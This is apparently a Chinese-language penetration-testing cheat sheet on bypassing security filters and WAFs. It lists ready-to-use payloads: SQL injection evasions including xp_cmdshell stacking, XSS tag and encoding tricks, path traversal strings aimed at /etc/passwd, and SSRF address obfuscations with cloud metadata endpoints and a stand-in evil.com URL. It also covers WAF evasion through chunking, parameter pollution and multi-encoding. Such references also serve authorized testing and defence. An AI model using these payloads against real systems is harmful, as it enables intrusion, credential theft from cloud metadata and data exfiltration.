# 绕过决策树

> 发现防护 ≠ 安全。必须验证防护的完整性和可绕过性。
> 核心公式：绕过 = 语义差异利用 + 边界条件探索 + 防护盲区发现

## 通用绕过决策树

```
发现防护措施
├─ 分析防护类型
│   ├─ 黑名单 → 遗漏项、编码绕过、同义替换、大小写
│   ├─ 白名单 → 白名单内的危险用法
│   ├─ 输入验证 → 验证逻辑缺陷、类型混淆、编码差异
│   └─ 输出编码 → 编码不一致、上下文逃逸
├─ 分析防护位置
│   ├─ WAF/反代层 → 与后端的解析差异
│   ├─ 应用层 → 绕过该层的其他入口
│   └─ 框架层 → 框架特性或配置缺陷
└─ 分析防护完整性
    ├─ 覆盖所有参数？
    ├─ 覆盖所有 HTTP 方法？
    ├─ 覆盖所有 Content-Type？
    └─ 覆盖所有编码方式？
```

## SQL 注入绕过

### 关键字过滤
```
大小写混写: UnIoN SeLeCt
双写: uniunionon selselectect
编码: hex/char()/unhex()
注释插入: un/**/ion sel/**/ect
同义替换: || 代替 or, && 代替 and
科学计数法: 1e0union / 1.0union
```

### 空格过滤
```
注释符: select/**/user/**/from
括号嵌套: select(user)from(dual)
换行符: %0a %0d %09 %0b %0c
反引号(MySQL): `select`user`from`
```

### 引号过滤
```
十六进制: 0x61646D696E (admin)
char()函数: char(97,100,109,105,110)
宽字节注入: %df%27 (GBK环境，吞掉反斜杠)
数值型: 不需要引号闭合
```

### 逗号过滤
```
from...for: substr(user from 1 for 1)
offset: limit 1 offset 2
join: select * from (select 1)a join (select 2)b
case when: case when 1=1 then 1 else 2 end
```

### 数据库特定
```
MySQL: /*!50000select*/ 版本注释 | {x select} 花括号 | @`'` 变量名
MSSQL: 堆叠 ;exec xp_cmdshell | 方括号 [select] | declare 变量
Oracle: || 拼接 | DBMS_PIPE.RECEIVE_MESSAGE 延时 | UTL_HTTP SSRF
PostgreSQL: $$string$$ 美元引用 | ::text 类型转换 | pg_sleep()
```

## XSS 绕过

### 标签/事件
```
冷门标签: <svg> <math> <details> <marquee> <audio> <video>
冷门事件: onfocus onblur oninput onanimationend onpointerenter
闭合变体: <script > <script/> <script\t>
伪协议: javascript: data:text/html;base64,
```

### JS 关键字
```
Unicode: \u0061lert
拼接: eval('al'+'ert(1)')
编码: String.fromCharCode(97,108,101,114,116)
模板字符串: ${alert(1)}
```

## 路径穿越绕过

```
编码: ..%2f ..%5c ..%c0%af(overlong UTF-8) ..%c1%9c(IIS)
双重编码: ..%255c
规范化: /etc/passwd/././ | //etc//passwd | ....//
反斜杠混用: ..\..\etc\passwd
截断: ../../../etc/passwd%00.jpg (旧版本)
协议: file:///etc/passwd
符号链接: 上传包含 symlink 的压缩包
```

## SSRF 绕过

### IP 表示
```
十进制: http://2130706433 (127.0.0.1)
八进制: http://0177.0.0.1
十六进制: http://0x7f.0x0.0x0.0x1
混合: http://127.1
IPv6: http://[::1] http://[::ffff:127.0.0.1]
```

### 域名/协议
```
DNS Rebinding: 第一次解析公网，第二次解析内网
URL解析差异: http://evil.com\@internal.server
协议: file:// gopher:// dict:// tftp://
重定向: 外网 URL 302 跳转到内网
```

### 云元数据
```
AWS: http://169.254.169.254/latest/meta-data/
GCP: http://metadata.google.internal/computeMetadata/v1/ (需 Metadata-Flavor: Google)
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01 (需 Metadata: true)
阿里云: http://100.100.100.200/latest/meta-data/
```

## WAF 通用绕过

```
协议层: 分块传输(Chunked) | HPP(?id=1&id=2'OR 1=1--) | Content-Type混淆 | HTTP方法覆盖
编码层: 多重编码(URL→HTML→Unicode) | 字符集差异(GBK/UTF-7/UTF-16) | 压缩传输(gzip)
逻辑层: 超长参数(超检测长度) | 多参数分散payload | 延迟触发(存储型/二次注入) | 冷门入口(Header/Cookie/Referer)
```

## Corner Case 速查

```
编码: 双重URL | Unicode变体(%u0027) | 宽字节(GBK %df%27) | Overlong UTF-8(%c0%ae=.)
语法: 注释嵌套 | 科学计数法 | 浮点数 | 负数 | 空白字符变体(\t\n\r\f\v)
协议: HPP | 分块传输 | Content-Type边界 | HTTP方法覆盖 | Host头注入
解析: 正则回溯(ReDoS) | JSON键重复(取前还是取后?) | XML DTD差异 | 路径规范化差异(Win vs Linux)
```
